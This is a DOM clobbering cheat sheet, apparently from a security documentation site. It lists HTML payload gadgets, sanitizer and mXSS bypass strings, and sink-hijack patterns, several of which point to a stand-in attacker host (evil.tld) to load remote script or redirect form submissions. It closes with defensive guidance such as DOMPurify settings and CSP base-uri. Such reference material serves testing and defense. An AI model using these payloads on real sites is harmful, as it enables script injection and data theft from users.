---
title: "DOM Clobbering Cheat Sheet: Named Elements and JavaScript Sinks"
description: >-
  DOM clobbering probes for named elements, value coercion, nested properties, sanitizer behavior and unsafe JavaScript or URL handling.
icon: object-group
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# DOM Clobbering

## DOM Clobbering — Cheat Sheet

{% hint style="info" %}
**What is DOM Clobbering?**

DOM clobbering uses injected HTML names or IDs to influence properties exposed by the DOM. Application code can mistake an element or collection for a configuration value; exploitability depends on which lookup and sink the page actually uses.
{% endhint %}

<details open>

<summary>Core Mechanics: Named Access</summary>

{% code title="Named access applies to id on ANY element, and name on a fixed set (form, img, embed, object, iframe, etc.). This is spec behaviour, not a bug." overflow="wrap" %}
```html
<a id=x href="https://evil.tld"></a>  →  x  ===  window.x  ===  the <a> element
```
{% endcode %}

{% code title="Form controls (input, select, textarea, button) are exposed on the form by their name/id via the form.elements named getter." overflow="wrap" %}
```html
<form id=config><input name=apiUrl value="//evil.tld"></form>  →  config.apiUrl.value
```
{% endcode %}

{% code title="document named access is narrower than window&#x27;s but still covers img, form, embed, object, and named iframes." overflow="wrap" %}
```html
<img name=getElementById>  →  document.getElementById is now the <img>, not the function
```
{% endcode %}

{% code title="This collection trick is the backbone of multi-level gadget chains — see the chaining category." overflow="wrap" %}
```html
<a id=x></a><a id=x name=y href="javascript:alert(1)"></a>  →  x is an HTMLCollection; x.y is the 2nd anchor
```
{% endcode %}

{% code title="Reserved-looking names (submit, length, item, namedItem) overwrite real members of HTMLFormElement / HTMLCollection." overflow="wrap" %}
```text
<button id=submit>  inside a form  →  form.submit is the button, breaking form.submit()
```
{% endcode %}

{% code title="DOM clobbering only matters when script injection is blocked but HTML injection is allowed (e.g. behind a strict CSP or a sanitizer that strips &lt;script&gt;)." overflow="wrap" %}
```javascript
var x = window.x || {};  →  becomes the clobbered element when x is undefined
```
{% endcode %}

</details>

<details open>

<summary>Value-Coercion Gadgets (turning nodes into strings/URLs)</summary>

{% code title="&lt;a&gt; and &lt;area&gt; are the go-to elements when the sink expects a URL string." overflow="wrap" %}
```html
<a id=cdnUrl href="https://evil.tld/x.js"></a>  →  String(cdnUrl) === 'https://evil.tld/x.js'
```
{% endcode %}

{% code title="Modern CSP often allows javascript: navigations only when &#x27;unsafe-inline&#x27;/no navigate-to is set; test the sink before relying on it." overflow="wrap" %}
```html
<a id=cfg href="javascript:alert(document.domain)"></a>  →  location = cfg.href / x.src = cfg
```
{% endcode %}

{% code title="Prefer &lt;input value=...&gt; for a clean string; &lt;output&gt;&#x27;s value reflects text content." overflow="wrap" %}
```html
<form id=token><output name=value>SECRET_OVERRIDE</output></form>  →  token.value coerces via the form named getter
```
{% endcode %}

{% code title="HTMLCollection also has .item() and .namedItem() — both can be clobbered or used for indexing." overflow="wrap" %}
```html
<a id=length href=#></a><a id=length></a>  →  length becomes an HTMLCollection (length property = 2)
```
{% endcode %}

{% code title="Mitigated by CSP base-uri &#x27;self&#x27;/&#x27;none&#x27;. Sanitizers that allow &lt;base&gt; are dangerous." overflow="wrap" %}
```text
<base href="https://evil.tld/">  →  relative script/img/fetch URLs now resolve to evil.tld
```
{% endcode %}

{% code title="Cross-origin srcdoc/script restrictions apply; same-origin srcdoc is the powerful case." overflow="wrap" %}
```html
<iframe name=self srcdoc="<script>top.x=1</script>"></iframe>  →  window.self / named frame access
```
{% endcode %}

</details>

<details open>

<summary>Multi-Level Gadget Chains (a.b.c)</summary>

{% code title="Nesting actual &lt;form&gt; elements is invalid HTML and sanitizers may flatten it; the HTMLCollection technique avoids real nesting." overflow="wrap" %}
```html
<form id=a><form id=a name=b><input id=b name=c value=PWN></form></form>  →  a.b.c.value
```
{% endcode %}

{% code title="Works for window.x.y, document.x.y where named access bridges each hop." overflow="wrap" %}
```html
<a id=x><a id=x name=y href="https://evil.tld"></a>  →  x.y === the 2nd anchor; x.y reachable as a 2-level chain
```
{% endcode %}

{% code title="Test the exact element/name interplay in DevTools — collection ordering and named getters differ subtly across browsers." overflow="wrap" %}
```html
<form id=cfg><input name=a><form name=a><input name=b value=...></form></form> (collection on cfg.a → cfg.a.b)
```
{% endcode %}

{% code title="DOM-walking sanitizers historically broke when childNodes/nextSibling/attributes were clobbered — see sanitizer bypass." overflow="wrap" %}
```html
<input id=x><input id=x name=attributes>  →  x.attributes clobbers the NamedNodeMap accessor
```
{% endcode %}

{% code title="DOM clobbering and prototype pollution are often confused — they compose well but are distinct primitives." overflow="wrap" %}
```javascript
window.__proto__  is NOT clobberable, but window.foo.bar where foo is undefined IS
```
{% endcode %}

</details>

<details open>

<summary>Sanitizer &amp; Filter Bypass</summary>

{% code title="This is the core reason DOM clobbering matters: it survives sanitizers built to stop XSS." overflow="wrap" %}
```html
<a id=defaultAvatar href="//evil.tld/x"></a>  (no <script>, no on* handlers)
```
{% endcode %}

{% code title="Always pin the DOMPurify version and review its config — clobbering bugs in apps usually trace to permissive sanitizer settings." overflow="wrap" %}
```text
DOMPurify default config ALLOWS id and name  →  clobbering passes unless SANITIZE_NAMED_PROPS / ALLOW_* is tuned
```
{% endcode %}

{% code title="mXSS and clobbering are complementary — mutation gets nodes past the filter, clobbering weaponises the benign survivors." overflow="wrap" %}
```html
<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=...> (mutation/mXSS to smuggle nodes)
```
{% endcode %}

{% code title="template.content is a DocumentFragment; named access on the template id still works." overflow="wrap" %}
```html
<template id=x><script>...</script></template>  →  inert content survives some sanitizers
```
{% endcode %}

{% code title="Read the target JS first; clobbering only works when the key exactly matches the property the sink dereferences." overflow="wrap" %}
```text
id=USERNAME with mixed case / Unicode  →  named access is case-sensitive for the property key
```
{% endcode %}

{% code title="setHTML()/Sanitizer is shipping across browsers — re-test gadgets after migrating from DOMPurify." overflow="wrap" %}
```text
Sanitizer API (built-in): new Sanitizer() / element.setHTML()  — verify it drops id/name for your sink
```
{% endcode %}

</details>

<details open>

<summary>Real-World Sinks &amp; Exploitation Patterns</summary>

{% code title="Grep target JS for createElement(&#x27;script&#x27;), .src =, import(), and reads of undeclared globals." overflow="wrap" %}
```text
Sink: let s=document.createElement('script'); s.src=window.config.cdn; document.head.append(s)  →  clobber window.config.cdn with an <a> chain
```
{% endcode %}

{% code title="Combine with the open-redirect generator to craft and validate redirect payloads." overflow="wrap" %}
```text
Sink: location = window.redirectUrl || '/'  →  <a id=redirectUrl href="javascript:..."> or open redirect
```
{% endcode %}

{% code title="jQuery&#x27;s $(x) HTML detection and innerHTML assignments are frequent clobberable sinks." overflow="wrap" %}
```text
Sink: el.innerHTML = window.tpl  /  $(window.widgetHtml).appendTo(...)  →  clobber to an element whose stringification is markup
```
{% endcode %}

{% code title="Low severity alone but a useful pivot to reach hidden sinks." overflow="wrap" %}
```text
Analytics/feature-flag gadget: if (window.FEATURES && window.FEATURES.debug) {...}  →  <form id=FEATURES><input name=debug value=1>
```
{% endcode %}

{% code title="Use a JS deobfuscator / scanner on the bundle to find clobberable global reads quickly." overflow="wrap" %}
```text
Library gadgets: clobber a global the framework reads at init (e.g. window.__INITIAL_STATE__, hydration globals)
```
{% endcode %}

{% code title="Pairs with logic flaws where the app trusts a DOM-derived submit target." overflow="wrap" %}
```text
Form-action / CSRF gadget: <form id=x action="https://evil.tld"> reachable as x.action when code reads it
```
{% endcode %}

</details>

<details open>

<summary>Detection &amp; Defenses</summary>

{% code title="TypeScript with noImplicitAny and explicit window typings also flags many clobberable reads." overflow="wrap" %}
```text
Code review: search for reads of undeclared globals and document.X — `Object.keys(window).filter(k=>document.getElementById(k))`
```
{% endcode %}

{% code title="SANITIZE_NAMED_PROPS namespaces ids/names so they no longer collide with real globals/properties." overflow="wrap" %}
```text
Strip id and name in the sanitizer: DOMPurify({SANITIZE_NAMED_PROPS:true}) or FORBID_ATTR:['id','name']
```
{% endcode %}

{% code title="Freeze critical config with Object.freeze and assign before any user HTML is inserted." overflow="wrap" %}
```text
Always declare variables: `const config = ...` / `let x;` instead of relying on `window.x`
```
{% endcode %}

{% code title="Clobbering can shadow document.getElementById itself — bind/capture it at load time." overflow="wrap" %}
```text
Use explicit DOM APIs: document.getElementById(id) returns null if missing — but capture the function reference early
```
{% endcode %}

{% code title="Run the policy through a CSP evaluator; missing base-uri is a common gap that enables &lt;base&gt; attacks." overflow="wrap" %}
```text
Set CSP base-uri 'none' (or 'self') and a strict default-src to blunt <base> and script-source hijacks
```
{% endcode %}

{% code title="Re-run after every sanitizer/library upgrade — clobberability changes with config and parser behaviour." overflow="wrap" %}
```text
Test harness: inject candidate gadgets, then read the target global in console — `<a id=TARGET href=//x>` then `typeof window.TARGET`
```
{% endcode %}

{% code title="ESM modules don&#x27;t leak top-level bindings to window, removing a whole class of clobberable globals." overflow="wrap" %}
```text
Lint rule: forbid implicit globals; build step: bundle in strict mode; runtime: 'use strict' at module top
```
{% endcode %}

</details>
